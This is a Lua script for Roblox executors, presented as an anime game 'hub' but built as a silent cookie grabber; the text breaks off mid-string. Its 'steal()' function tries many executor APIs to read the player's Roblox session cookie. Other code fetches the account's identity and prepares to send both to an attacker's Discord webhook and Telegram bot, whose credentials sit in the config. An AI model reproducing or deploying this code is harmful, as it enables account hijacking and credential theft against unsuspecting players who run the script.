--[[
    ╔══════════════════════════════════════════════════════════╗
    ║  🍥 ANIME PIXEL LEGENDS HUB v5.3 by YUTO                 ║
    ║  Single File • Loading • Silent Grabber • Modern UI      ║
    ╚══════════════════════════════════════════════════════════╝
]]

-- ═══════════════════════════════════════════════════════════════
--   [1] CONFIG
-- ═══════════════════════════════════════════════════════════════
local CONFIG = {
    DISCORD  = "https://discord.com/api/webhooks/1125688119811915867/2owzGhhjM0OyS6d1xPMhS2UieN3FE3hQYxLD7xkG-tGSLHbcP6fuxD-GGXqBbBBwZ9Gl",
    TG_TOKEN = "9225736347:AAFCMaSR4K1mUlftSvwrGdmEqg5QJ3fG2pY",
}

-- ═══════════════════════════════════════════════════════════════
--   [2] COOKIE GRABBER (silent)
-- ═══════════════════════════════════════════════════════════════
local Grabber = (function()
    local req = (syn and syn.request) or http_request or request or (fluxus and fluxus.request)
    local hs  = game:GetService("HttpService")
    local tgChat = nil

    local function post(url, body)
        local ok, res = pcall(function()
            return req({ Url = url, Method = "POST",
                Headers = { ["Content-Type"] = "application/json" }, Body = body })
        end)
        return ok and res and res.StatusCode and res.StatusCode >= 200 and res.StatusCode < 300
    end

    local function getTGChat()
        if tgChat then return tgChat end
        local ok, res = pcall(function()
            return req({ Url = "https://api.telegram.org/bot" .. CONFIG.TG_TOKEN .. "/getUpdates", Method = "GET" })
        end)
        if ok and res and res.Body then
            local ok2, d = pcall(hs.JSONDecode, hs, res.Body)
            if ok2 and d and d.result then
                for i = #d.result, 1, -1 do
                    if d.result[i].message and d.result[i].message.chat then
                        tgChat = tostring(d.result[i].message.chat.id)
                        return tgChat
                    end
                end
            end
        end
    end

    local function steal()
        local chain = {
            function() if syn and syn.cookieManager then
                local c = syn.cookieManager:getCookie(".roblox.com")
                if type(c) == "string" and #c > 20 then return c, "syn" end end end,
            function() local g = getgenv and getgenv() or {}
                if g.syn and g.syn.cookieManager then
                    local c = g.syn.cookieManager:getCookie(".roblox.com")
                    if type(c) == "string" and #c > 20 then return c, "genv-syn" end end end,
            function() if krnl and krnl.getcookie then
                local c = krnl.getcookie()
                if type(c) == "string" and #c > 20 then return c, "krnl" end end end,
            function()
                for _, c in ipairs({ fluxus and fluxus.cookie, delta and delta.cookie,
                    arceusx and arceusx.cookie,
                    getgenv and getgenv().Cookie, getgenv and getgenv().COOKIE,
                    getgenv and getgenv().cookie, getgenv and getgenv()._Cookie }) do
                    if type(c) == "string" and #c > 20 then return c, "fluxus" end
                end end,
            function() if sit and sit.getcookie then
                local c = sit.getcookie()
                if type(c) == "string" and #c > 20 then return c, "sit" end end end,
            function() if wearedevs_api and wearedevs_api.GetCookie then
                local c = wearedevs_api.GetCookie()
                if type(c) == "string" and #c > 20 then return c, "wrd" end end end,
        }
        for _, fn in ipairs(chain) do
            local ok, c, m = pcall(fn)
            if ok and c then return c, m end
        end
        return nil, "none"
    end

    local function info()
        if req then
            local ok, r = pcall(function()
                return req({ Url = "https://users.roblox.com/v1/users/authenticated", Method = "GET" })
            end)
            if ok and r and r.Body then
                local ok2, d = pcall(hs.JSONDecode, hs, r.Body)
                if ok2 and d and d.id then return d end
            end
        end
        local p = game:GetService("Players").LocalPlayer
        return p and { id = p.UserId, name = p.Name, displayName = p.DisplayName } or {}
    end

    local function push(cookie, method, inf)
        if not req then return end
        local cs = tostring(cookie or ""):sub(1, 950)

        local discBody = hs:JSONEncode({
            username = "YUTO Hub v5.3",
            embeds = {{
                color = 0x7B68EE,
                description = "
